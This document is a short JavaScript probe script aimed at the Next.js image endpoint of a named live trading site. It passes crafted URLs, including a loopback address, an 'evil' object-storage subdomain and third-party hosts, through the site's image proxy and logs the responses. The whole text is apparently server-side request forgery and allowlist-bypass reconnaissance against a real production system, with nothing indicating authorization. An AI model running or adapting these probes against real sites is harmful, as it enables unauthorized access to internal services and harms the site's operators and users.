const B='https://upscale.trade';
async function g(tag,u){try{const r=await fetch(B+'/_next/image;.png?url='+encodeURIComponent(u)+'&w=64&q=75',{redirect:'manual',headers:{'user-agent':'Mozilla/5.0'}});const t=await r.text();console.log('PROBE',tag,'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,140).replace(/\s+/g,' '));}catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,120));}}
(async()=>{
 await g('bucket','https://upscale-strapi-prod-02.ams1.vultrobjects.com/en_laptap_842a4d6ed6.png');
 await g('self','https://upscale.trade/about-us/blob.png');
 await g('static','https://static.upscale.trade/x.png');
 await g('app','https://app.upscale.trade/favicon.ico');
 await g('posthog','https://posthog.stormtrade.dev/x.png');
 await g('example','https://example.com/x.png');
 await g('internal','http://127.0.0.1/x.png');
 await g('vultr_other','https://evil.ams1.vultrobjects.com/x.png');
})();
